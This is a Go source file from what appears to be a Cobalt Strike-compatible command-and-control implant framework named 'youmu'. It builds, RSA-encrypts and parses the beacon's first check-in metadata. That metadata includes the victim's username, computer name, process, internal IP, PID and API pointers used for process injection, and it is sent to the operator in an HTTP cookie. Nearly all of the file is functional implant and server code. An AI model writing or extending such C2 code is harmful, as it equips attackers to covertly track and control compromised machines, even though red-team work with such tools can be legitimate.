package protocol

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"net"
	"strings"

	youmucrypto "youmu/pkg/crypto"
)

// Metadata is the initial check-in data sent by the youmu.
// Format (CS 4.1+ compatible, all big-endian):
//
//	[2B magic=0xBEEF] [4B meta_len] [16B global_key] [2B charset_ansi] [2B charset_oem]
//	[4B beacon_id] [4B pid] [2B port] [1B flags] [1B os_major] [1B os_minor] [2B os_build]
//	[4B ptr_func] [4B ptr_gmh] [4B ptr_gpa] [4B internal_ip]
//	[NTS computer\tuser\tprocess]
type Metadata struct {
	GlobalKey    [16]byte
	CharsetANSI  uint16
	CharsetOEM   uint16
	BeaconID     uint32
	PID          uint32
	Port         uint16
	Flags        uint8
	OSMajor      uint8
	OSMinor      uint8
	OSBuild      uint16
	PtrFunc      uint32 // Smart Inject: function pointer (0 if not available)
	PtrGMH       uint32 // Smart Inject: GetModuleHandle pointer
	PtrGPA       uint32 // Smart Inject: GetProcAddress pointer
	InternalIP   net.IP
	Computer     string
	Username     string
	ProcessName  string
}

// NewRandomGlobalKey generates a random 16-byte global key.
func NewRandomGlobalKey() [16]byte {
	var key [16]byte
	rand.Read(key[:])
	return key
}

// DeriveKeys derives AES and HMAC keys from the global key.
// Returns (aesKey, hmacKey, globalKey).
func (m *Metadata) DeriveKeys() (aesKey, hmacKey [16]byte) {
	return youmucrypto.DeriveKeys(m.GlobalKey)
}

// Encode serializes the metadata into the CS-compatible binary format.
// The metadata is prefixed with magic bytes and length, ready for RSA encryption.
func (m *Metadata) Encode() []byte {
	buf := make([]byte, 0, 256)

	// Build the info string: computer\tuser\tprocess
	infoStr := fmt.Sprintf("%s\t%s\t%s", m.Computer, m.Username, m.ProcessName)
	infoBytes := []byte(infoStr)

	// Global key (16 bytes)
	buf = append(buf, m.GlobalKey[:]...)

	// Charset (2+2 bytes, big-endian)
	charsetANSI := make([]byte, 2)
	charsetOEM := make([]byte, 2)
	binary.BigEndian.PutUint16(charsetANSI, m.CharsetANSI)
	binary.BigEndian.PutUint16(charsetOEM, m.CharsetOEM)
	buf = append(buf, charsetANSI...)
	buf = append(buf, charsetOEM...)

	// Beacon ID (4 bytes)
	beaconIDBytes := make([]byte, 4)
	binary.BigEndian.PutUint32(beaconIDBytes, m.BeaconID)
	buf = append(buf, beaconIDBytes...)

	// PID (4 bytes)
	pidBytes := make([]byte, 4)
	binary.BigEndian.PutUint32(pidBytes, m.PID)
	buf = append(buf, pidBytes...)

	// Port (2 bytes)
	portBytes := make([]byte, 2)
	binary.BigEndian.PutUint16(portBytes, m.Port)
	buf = append(buf, portBytes...)

	// Flags (1 byte)
	buf = append(buf, m.Flags)

	// OS version (1+1+2 bytes)
	buf = append(buf, m.OSMajor)
	buf = append(buf, m.OSMinor)
	osBuildBytes := make([]byte, 2)
	binary.BigEndian.PutUint16(osBuildBytes, m.OSBuild)
	buf = append(buf, osBuildBytes...)

	// Smart Inject pointers (4+4+4 bytes)
	ptrFunc := make([]byte, 4)
	ptrGMH := make([]byte, 4)
	ptrGPA := make([]byte, 4)
	binary.BigEndian.PutUint32(ptrFunc, m.PtrFunc)
	binary.BigEndian.PutUint32(ptrGMH, m.PtrGMH)
	binary.BigEndian.PutUint32(ptrGPA, m.PtrGPA)
	buf = append(buf, ptrFunc...)
	buf = append(buf, ptrGMH...)
	buf = append(buf, ptrGPA...)

	// Internal IP (4 bytes, little-endian for IPv4)
	ip4 := m.InternalIP.To4()
	if ip4 != nil {
		buf = append(buf, ip4...)
	} else {
		buf = append(buf, 0, 0, 0, 0)
	}

	// Info string (null-terminated)
	buf = append(buf, infoBytes...)

	// Prepend magic and length
	metaLen := make([]byte, 4)
	binary.BigEndian.PutUint32(metaLen, uint32(len(buf)))

	result := make([]byte, 0, 2+4+len(buf))
	// Magic: 0xBEEF
	result = append(result, 0xBE, 0xEF)
	result = append(result, metaLen...)
	result = append(result, buf...)

	return result
}

// EncryptAndEncode encrypts the metadata with RSA and base64-encodes it.
// This is the final form sent in the HTTP Cookie during first check-in.
func (m *Metadata) EncryptAndEncode(pubKeyPEM []byte) (string, error) {
	plaintext := m.Encode()

	pubKey, err := youmucrypto.ParsePublicKeyPEM(pubKeyPEM)
	if err != nil {
		return "", fmt.Errorf("parse public key: %w", err)
	}

	encrypted, err := youmucrypto.RSAEncrypt(pubKey, plaintext)
	if err != nil {
		return "", fmt.Errorf("RSA encrypt: %w", err)
	}

	return base64.StdEncoding.EncodeToString(encrypted), nil
}

// DecryptMetadata decrypts RSA-encrypted metadata on the server side.
func DecryptMetadata(base64Data string, privKeyPEM []byte) (*Metadata, error) {
	encrypted, err := base64.StdEncoding.DecodeString(base64Data)
	if err != nil {
		return nil, fmt.Errorf("base64 decode: %w", err)
	}

	privKey, err := youmucrypto.ParsePrivateKeyPEM(privKeyPEM)
	if err != nil {
		return nil, fmt.Errorf("parse private key: %w", err)
	}

	plaintext, err := youmucrypto.RSADecrypt(privKey, encrypted)
	if err != nil {
		return nil, fmt.Errorf("RSA decrypt: %w", err)
	}

	return ParseMetadata(plaintext)
}

// ParseMetadata parses the binary metadata format into a Metadata struct.
func ParseMetadata(data []byte) (*Metadata, error) {
	if len(data) < 2+4 {
		return nil, fmt.Errorf("metadata too short: %d bytes", len(data))
	}

	// Check magic
	if data[0] != 0xBE || data[1] != 0xEF {
		return nil, fmt.Errorf("invalid metadata magic: 0x%02x%02x", data[0], data[1])
	}

	// Read meta length
	metaLen := binary.BigEndian.Uint32(data[2:6])
	if uint64(len(data)) < uint64(6+metaLen) {
		return nil, fmt.Errorf("metadata truncated: expected %d bytes, got %d", 6+metaLen, len(data))
	}

	// Parse the payload (starts at offset 6)
	payload := data[6 : 6+metaLen]
	if len(payload) < 51 {
		return nil, fmt.Errorf("metadata payload too short: %d bytes", len(payload))
	}

	m := &Metadata{}
	offset := 0

	// Global key (16 bytes)
	copy(m.GlobalKey[:], payload[offset:offset+16])
	offset += 16

	// Charset (2+2 bytes)
	m.CharsetANSI = binary.BigEndian.Uint16(payload[offset : offset+2])
	offset += 2
	m.CharsetOEM = binary.BigEndian.Uint16(payload[offset : offset+2])
	offset += 2

	// Beacon ID (4 bytes)
	m.BeaconID = binary.BigEndian.Uint32(payload[offset : offset+4])
	offset += 4

	// PID (4 bytes)
	m.PID = binary.BigEndian.Uint32(payload[offset : offset+4])
	offset += 4

	// Port (2 bytes)
	m.Port = binary.BigEndian.Uint16(payload[offset : offset+2])
	offset += 2

	// Flags (1 byte)
	m.Flags = payload[offset]
	offset++

	// OS version (1+1+2 bytes)
	m.OSMajor = payload[offset]
	offset++
	m.OSMinor = payload[offset]
	offset++
	m.OSBuild = binary.BigEndian.Uint16(payload[offset : offset+2])
	offset += 2

	// Smart Inject pointers (4+4+4 bytes)
	m.PtrFunc = binary.BigEndian.Uint32(payload[offset : offset+4])
	offset += 4
	m.PtrGMH = binary.BigEndian.Uint32(payload[offset : offset+4])
	offset += 4
	m.PtrGPA = binary.BigEndian.Uint32(payload[offset : offset+4])
	offset += 4

	// Internal IP (4 bytes)
	m.InternalIP = net.IP(payload[offset : offset+4])
	offset += 4

	// Info string (remaining bytes, tab-separated)
	infoStr := string(payload[offset:])
	parts := strings.SplitN(infoStr, "\t", 3)
	if len(parts) >= 1 {
		m.Computer = parts[0]
	}
	if len(parts) >= 2 {
		m.Username = parts[1]
	}
	if len(parts) >= 3 {
		m.ProcessName = parts[2]
	}

	return m, nil
}

// GenerateBeaconID generates a random 32-bit beacon ID.
func GenerateBeaconID() uint32 {
	b := make([]byte, 4)
	rand.Read(b)
	return binary.BigEndian.Uint32(b)
}
